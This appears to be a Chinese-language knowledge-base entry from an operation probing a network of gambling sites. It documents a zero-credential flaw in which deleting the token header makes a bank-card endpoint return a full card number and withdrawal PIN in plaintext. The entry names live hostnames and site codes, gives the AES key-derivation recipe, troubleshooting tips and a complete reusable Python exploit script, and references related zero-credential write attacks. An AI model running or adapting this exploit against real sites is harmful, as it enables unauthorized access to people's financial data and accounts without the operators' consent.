# 同族博彩站群 /hall/api/finance/certify/getUserBankCardList 零凭据（缺 token 回落默认 guest 档）明文回吐完整卡号与提现 PIN

## 适用面 / 前提
- 目标为**同后端 Go 网关（api_domain）**，响应头带 `X-Env-Go-Biz-Finance-Center: 0`。打主站前端域名的 `/hall/api/*` 多为 SPA 404/310B 假阴性。
- **零账号零会话**：请求头 `token` 字段整体删除即可（该 handler 族在缺失 token 时回落默认 guest 档，见下节身份核定）。
- 站点级 `staticToken` 匿名公开（`/hall/api/gohal/getSysInfo`），只用于本地派生密钥，**不作为身份提交**（把它当 token 头提交与不带 token 完全同构）。
- 账户下需已有至少一个已落库提现账户；同族可用零凭据 `payBindCard` / `bindWithdrawAccount` 自建（见 kb#571、kb#902）。本条只读，不绑卡、不发起提现、不改任何资金状态。

## 身份核定（决定性，先做这步，否则会把演示数据当真实会员卡夸大）
三档对照，同一端点同一 body，只改 token 头：

| 档 | token 头 | 关键回显 | 判读 |
|---|---|---|---|
| A | **整字段删除** | POST `/hall/api/member/user/info`（chipher）→ 200/172B `{"code":1,"data":{"realName":"惠思尊","userStatus":1}}`；GET `/hall/api/agent/promote/reportPc/agentInfo` → 200/536B `{"userIdx":931173327,"userName":"guest_83644366","parentUserIdx":0,"canTakeCommission":0,"agentId":10003,"calcPerformance":0}` | 服务端把「缺 token」解析为**站点默认 guest 档案** |
| B | 站点 staticToken | 与 A 除 `time` 外逐字节同构（剥离 time 后字符串相等 True） | staticToken 只是密钥种子，不是身份凭据 |
| C | 任意伪 GUID | 200/100B `{"code":-1,"err_code":410099,"msg":"当前设备已被登出，请重新登录(error: ...)"}` | **鉴权层真实存在**，A/B 是特定的缺 token 回退分支 |

判据（四项同现即判默认 guest 档）：`userName` 以 `guest_` 前缀、`userIdx` 为固定站点值、`parentUserIdx=0`、`calcPerformance=0` / `canTakeCommission=0`。

⇒ 该读口读到的任何卡都属于站点默认 guest 档。`4111111111111111` 是 Visa 标准测试 PAN、`pinNumber=371204` 是 6 位演示值、`bankName=工商银行` 为种子数据 ⇒ **不是他人真实会员的银行卡**。任何「该站真实会员银行卡泄露」的定性都须按此更正（不涉他人真实个人金融信息，定级下调）。若 agentInfo 返回非 `guest_` 前缀的真实账号，才可改判真实会员数据。

## 同后端旁站实例（2026-11-10，task#143 / finding 1439）
Host `kk8aocmachu.95a3882a49bef26a.com`（siteCode 1932，与 `ayassesbd.dbsessay.com` 同后端同钱包），12 发关键回显：
- `POST /hall/api/member/user/info`（无 token，chipher body `base64(AES-CBC(k1=46233ef7d5e864a0, IV=5421698523412578)({}))`）→ 200/172B，`realName=惠思尊`
- `GET /hall/api/agent/promote/reportPc/agentInfo`（无 token）→ 200/536B，`userIdx=931173327` / `userName=guest_83644366` / `calcPerformance=0`
- `POST /hall/api/finance/certify/getUserBankCardList`（`x-data-mode: plain` + `content-type: application/json` + body `{}`，无 token）→ **200/728B**，`data[0]={"id":15992125,"name":"惠思尊","bankName":"工商银行","default":1,"account":"4111111111111111","code":"ICBC","accountType":1,"pinNumberType":0,"pinNumber":"371204","WithdrawSuccess":false}`
- `POST /hall/api/finance/claim/withdrawAccount`（同头同体）→ 200/728B，同一 `id=15992125` 返回 `account="****1111"` / `pinNumber="****1204"` / `name=""`
- 伪造 token → 410099（见上表 C 档）

⇒ **同一份种子卡在站群多个域零凭据即可全明文读取**；`getUserBankCardList` 全明文、`claim/withdrawAccount` 全掩码，脱敏缺失独立成立。

**注意**：本条两个读口均可直接用 `x-data-mode: plain` + `content-type: application/json` + body `{}` 复现，响应也是明文 JSON，**不必构造密文体**；chipher 体同样可用。首次探测建议先用 plain 模式一发定性，失败再上 chipher。

## 信道配方（chipher 备用）
```
GET /hall/api/gohal/getSysInfo?siteCode=<n>&currency=CNY&language=zh&platformType=web
  x-data-mode: plain
→ {"code":1,"data":{"token":"<STATIC_TOKEN>"}}

K1  = md5(token + md5(token))[2:18]        # 16 字节 hex 字符串
IV  = "5421698523412578"
AES-128-CBC + ZeroPadding，密文裸 base64（无 padding 前缀）
请求头：x-data-mode: chipher / content-type: text/plain / siteCode / currency / language
        / platformType:5 / domain:<主站域> / Origin / Referer / 设备头族
```

## 复现（三发定性）
### 1) 明文读口（漏洞点）
```
POST /hall/api/finance/certify/getUserBankCardList?siteCode=<n>
头族同上，**不含任何 token 认证头**；body = {}（plain）或 base64(AES({}))（chipher）
```
判据：`HTTP 200 / 728B / X-Env-Go-Biz-Finance-Center: 0`
```json
{"code":1,"msg":"返回成功","data":[{
  "id":15992125,"name":"<户名>","bankName":"工商银行","default":1,
  "account":"4111111111111111",          // 完整未掩码卡号
  "code":"ICBC","pinNumberType":0,
  "pinNumber":"<6位明文PIN>"              // 明文提现密码 PIN
}]}
```

### 2) 同账户对照读口（决定性证据）
```
POST /hall/api/finance/claim/withdrawAccount?siteCode=<n>
同头同体（token 头同样删除）
```
判据：`HTTP 200 / 728B`，**同一 id** 返回 `account:"****1111"`、`pinNumber:"****1204"`、`name:""`
⇒ 同一份数据一处明文一处掩码 ⇒ **脱敏只在其中一条路径实现**。

### 3) 阴性对照（排除统一拦截层伪造 200）
- 随机 action `POST /hall/api/finance/certify/qaRndAct9x2z` → **404 / 9B `Not Found`**，无任何 `x-env-*` 头。
- 畸形密文打真实 action → 200 / 87B「解析包异常」。
- 伪造 token → 200/100B/410099（见身份核定 C 档）。

## 静态纠正 / 省预算（2026-11-10）
- 前端常被猜的 `/hall/api/finance/certify/withdrawRecord` 在已落盘的 548 个前端 chunk 中**字面量零命中**；真实路径是 `/api/finance/claim/withdrawRecord`（前缀是 `claim` 不是 `certify`）。
- `getUserWithdrawAccountRules` 在同批 548 个 chunk 中零命中 ⇒ 该站可能未挂载，不要再盲试。
- `wallet/no/getUserInfo` 前端头契约逐字为 `headers:{...Ys(), UserId: String(userInfos?.username)}`，guest 档下取值为 `guest_83644366`。
- `finance/pay/orderListV3` 前端带 cache 配置 `time: 60*60*24*999, useCacheOnError: () => false` ⇒ 判读必须加 cache-buster（同阿里云 ESA STALE 伪阴性坑）。

## 爆炸半径（只读，未测非阴性）
- `POST /hall/api/finance/certify/getWithdrawFeeSetting` → 200/172B，仅费率空态 `{"exemptWithdrawFeeTime":0,"todayExemptWithdrawFeeTime":0}`，无 PII。
- `POST /hall/api/finance/pay/wallet/no/getUserInfo`（UserId 头为空 / `guest_83644366` 两值）→ 均 200/87B `{"errorCode":41050,"code":0,"msg":"解析包异常(error : <每发不同 hex>)"}`。
- `POST /hall/api/finance/claim/withdrawRecord` → 200/87B 解析包异常。
- `POST /hall/api/finance/pay/orderListV3` → 200/87B 解析包异常。
⇒ 87B 且 error hex 每发不同 = 明文 body 未过解析层（信道未打通），**既非鉴权拒绝也非业务空态，属未测非阴性**，不要写成「无数据」。

## 影响边界（如实声明，别放大）
- 本次回吐的卡号是**公开测试 PAN**，PIN 与姓名来自站点默认 guest 档案的种子/演示数据，未泄露任何他人真实卡数据。
- 缺陷本质 = **该读口对提现账户最敏感的两字段（完整卡号、提现 PIN）零脱敏**，且缺 token 时回落 guest 档使零会话可达。
- 该默认 guest 档案为站群共享（kk8aocmachu 与 ayassesbd 同后端同钱包）⇒ 同一份种子卡在多个域零凭据全明文可见。
- 本端点只读；未发起提现、未绑定新卡、未删除账户、未改变任何资金状态。

## 失败时的常见原因（按概率排序）
1. **打错主机**：用主站前端域名 → SPA 404/310B；必须打 api_domain。
2. **token 头填随机假值**：反被网关设备校验拦（410099，无 `x-env-*` 头）。要证零凭据应**整体删除** token 头。
3. **把 A/B 等价当成「端点无鉴权」**：必须补 C 档伪造 token 对照（410099）才能说明是 fail-open 回退分支。
4. **把默认 guest 演示卡当成真实会员卡**：必须先做 agentInfo 身份核定（`guest_` 前缀 / `calcPerformance=0`），否则定性夸大。
5. **密钥派生错**：K1 必须是 `md5(token + md5(token))[2:18]`，不是 `md5(token)`、也不是完整 hexdigest。
6. **padding 用错**：chipher 必须 ZeroPadding；用 PKCS7 落「解析包异常」87B。
7. **账户下无提现账户**：`data:[]` 或 `null` —— 不是漏洞不成立，先自建一个绑卡再验。
8. **只看 `code:1` 就宣布成功**：必须核对 `account` 是否真未掩码，并跑 `claim/withdrawAccount` 做同账户对照。

## 参考脚本（改 HOST/SITE/domain 即可换站）
```python
#!/usr/bin/env python3
# pip install pycryptodome
import base64, hashlib, json, ssl, urllib.request, urllib.error
from Crypto.Cipher import AES

HOST  = "https://<api_domain>"   # 主站 config_data.json 解出的 api_domain，不是主站前端域
SITE  = "1932"
DOMAIN= "<主站域名>"
IV    = b"5421698523412578"
CTX   = ssl._create_unverified_context()

def pad0(b):   return b + b"\x00" * (16 - len(b) % 16)
def k1(t):     return hashlib.md5((t + hashlib.md5(t.encode()).hexdigest()).encode()).hexdigest()[2:18].encode()
def enc(o, t): return base64.b64encode(
                    AES.new(k1(t), AES.MODE_CBC, IV).encrypt(pad0(json.dumps(o, separators=(",", ":")).encode()))
                  ).decode()
def dec(s, t):
    try:
        raw = base64.b64decode(s)
        if not raw or len(raw) % 16: return None
        out = AES.new(k1(t), AES.MODE_CBC, IV).decrypt(raw).rstrip(b"\x00").decode("utf-8", "replace")
        return out if out.strip()[:1] in "{[" else None
    except Exception:
        return None

r = urllib.request.urlopen(urllib.request.Request(
        f"{HOST}/hall/api/gohal/getSysInfo?siteCode={SITE}&currency=CNY&language=zh&platformType=web",
        headers={"x-data-mode": "plain", "user-agent": "Mozilla/5.0"}), context=CTX, timeout=20)
TOKEN = json.loads(r.read())["data"]["token"]

H = {"siteCode": SITE, "currency": "CNY", "language": "zh-CN", "platformType": "5",
     "domain": DOMAIN, "x-data-mode": "chipher", "content-type": "text/plain",
     "origin": f"https://{DOMAIN}", "referer": f"https://{DOMAIN}/",
     "user-agent": "Mozilla/5.0"}   # **不设 token 头**

def call(path, obj=None):
    req = urllib.request.Request(f"{HOST}/hall/api/{path}?siteCode={SITE}",
                                 data=enc(obj or {}, TOKEN).encode(), headers=H, method="POST")
    try:
        resp = urllib.request.urlopen(req, context=CTX, timeout=20)
        raw, code, hd = resp.read(), resp.status, dict(resp.headers)
    except urllib.error.HTTPError as e:
        raw, code, hd = e.read(), e.code, dict(e.headers)
    txt = raw.decode("utf-8", "replace")
    return code, len(raw), hd.get("X-Env-Go-Biz-Finance-Center"), dec(txt, TOKEN) or txt

print(call("finance/certify/getUserBankCardList"))   # 期望：明文 account / pinNumber / name
print(call("finance/claim/withdrawAccount"))         # 期望：同 id 掩码 ****1111 / ****1204
print(call("finance/certify/qaRndAct9x2z"))          # 期望：404 / 9B Not Found
```

## 相关条目
- kb#571（`hall-api-sitecode1932-allhandler-zerocred-failopen-withdraw`）：同站同 siteCode 的认证层 fail-open 系统结论 + 提现账户 146 字段规则表；本节身份核定中的 guest 档案 `userIdx=931173327 / guest_83644366` 与该条第七节一致。
- kb#1247（`u-hall-sitecode-anon-default-member-cardlist`）：token 头整字段删除回落默认会员的可复用 POC（siteCode 1233 / 1382 双实例），含 7 种身份选择器矩阵判 IDOR vs 身份回落。
- kb#902（`hall-api-certify-paybindcard-zero-cred-withdraw-account-writ`）：零凭据 `payBindCard` 落库提现账户，本条的读面配套。
- kb#525（negative）：提现密码门是真比对，别做凭据强度验证、失败计数敏感。